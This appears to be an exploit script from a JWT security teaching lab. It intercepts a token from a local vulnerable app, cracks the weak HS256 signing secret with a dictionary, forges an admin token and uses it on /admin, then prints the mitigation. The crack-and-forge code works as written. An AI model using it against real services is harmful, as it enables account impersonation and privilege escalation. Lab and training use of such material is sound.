# =============================================================================
#  jwt-security-lab  —  Exploit: Weak Secret Offline Brute-Force  (VULN-03)
#  Author : Karim Deghidy
#
#  HS256 tokens are signed with a symmetric HMAC-SHA256 key. If that key is
#  a short, human-memorable string, an attacker who intercepts any valid token
#  can recover the secret entirely offline — no server interaction required
#  during the cracking phase.  Once the secret is known, arbitrary payloads
#  (any user, any role, any expiry) can be signed and accepted as legitimate.
#
#  Real-world tooling: hashcat mode 16500 can test billions of candidates/sec
#  using GPU acceleration.  This script demonstrates the concept with a small
#  representative wordlist.
#
#  Mapped to: CWE-916 (Use of Password Hash With Insufficient Computational
#             Effort), OWASP API2:2023 — Broken Authentication
#
#  Prerequisites: app.py running on http://127.0.0.1:5000
#  Usage        : python attacks/brute_force.py
# =============================================================================

import requests
import jwt
import json
import sys
import time
import datetime

TARGET = "http://127.0.0.1:5000"

SEPARATOR = "─" * 60

# Representative wordlist — production attacks use millions of entries via
# hashcat / john with rockyou.txt or domain-specific mutations.
WORDLIST = [
    "secret", "password", "123456", "jwt_secret", "mysecret",
    "supersecret", "token", "key", "private", "jwt",
    "secret123", "password123", "admin", "qwerty", "letmein",
    "welcome", "monkey", "dragon", "master", "abc123",
    "iloveyou", "sunshine", "princess", "football", "shadow",
    "changeme", "trustno1", "hello", "pass", "test",
]


def crack_secret(token: str, wordlist: list) -> str | None:
    """
    Offline dictionary attack against an HS256 JWT signature.
    Each candidate is used to verify the token's HMAC — a matching signature
    confirms the secret without any network traffic.
    """
    print(f"\n[*] Initiating offline signature analysis...")
    print(f"[*] Candidate pool: {len(wordlist)} entries\n")

    for idx, candidate in enumerate(wordlist, start=1):
        try:
            jwt.decode(token, candidate, algorithms=["HS256"])
            return candidate                    # signature verified — secret recovered
        except jwt.InvalidSignatureError:
            print(f"    [{idx:03d}] '{candidate}' — mismatch")
        except jwt.ExpiredSignatureError:
            return candidate                    # expired but signature is valid
        except Exception:
            pass

    return None


def forge_token(secret: str, username: str = "attacker") -> str:
    """
    Mint a fully signed JWT with arbitrary claims using the recovered secret.
    The resulting token is cryptographically indistinguishable from a server-issued one.
    """
    payload = {
        "user": username,
        "role": "admin",
        "exp" : datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=1),
    }
    return jwt.encode(payload, secret, algorithm="HS256")


def main():
    print(f"\n{'=' * 60}")
    print("  VULN-03  |  Weak Secret Brute-Force  |  Karim Deghidy")
    print(f"{'=' * 60}")

    # Phase 1 — intercept a valid token (simulate network capture / response logging)
    print("\n[1] Intercepting a valid JWT (simulating traffic capture)...")
    resp = requests.post(f"{TARGET}/login", json={"username": "karim", "password": "password1"})
    if resp.status_code != 200:
        print(f"[!] Could not obtain token: {resp.text}")
        sys.exit(1)

    token = resp.json()["token"]
    print(f"[+] Token intercepted: {token[:60]}...")

    # Phase 2 — offline cracking (no further server contact needed)
    print("\n[2] Running offline dictionary attack against HMAC signature...")
    t0     = time.perf_counter()
    secret = crack_secret(token, WORDLIST)
    elapsed = time.perf_counter() - t0

    if not secret:
        print("\n[-] Secret not recovered — expand wordlist or use hashcat.")
        sys.exit(1)

    print(f"\n[!!!] SECRET RECOVERED: '{secret}'  ({elapsed:.3f}s)")
    print(f"      Attacker now has full signing authority over all tokens.")

    # Phase 3 — forge a privileged token
    print("\n[3] Minting forged admin token with recovered secret...")
    forged = forge_token(secret)
    print(f"[+] Forged token: {forged[:60]}...")

    # Phase 4 — authenticate as admin
    print("\n[4] Presenting forged token to /admin...")
    resp = requests.get(f"{TARGET}/admin", headers={"Authorization": f"Bearer {forged}"})
    print(f"\n    HTTP {resp.status_code}  →  {json.dumps(resp.json(), indent=4)}")

    if resp.status_code == 200:
        print("\n[!!!] EXPLOIT SUCCESSFUL")
        print("      Attacker holds signing authority — can impersonate any user at any privilege level.\n")
    else:
        print("\n[-] Access denied.")

    print(f"\n{SEPARATOR}")
    print("  Root Cause : Short, dictionary-guessable HMAC secret.")
    print("  Mitigation : Generate a cryptographically random 256-bit key:")
    print("               import secrets")
    print("               SECRET_KEY = secrets.token_hex(32)")
    print(SEPARATOR)


if __name__ == "__main__":
    main()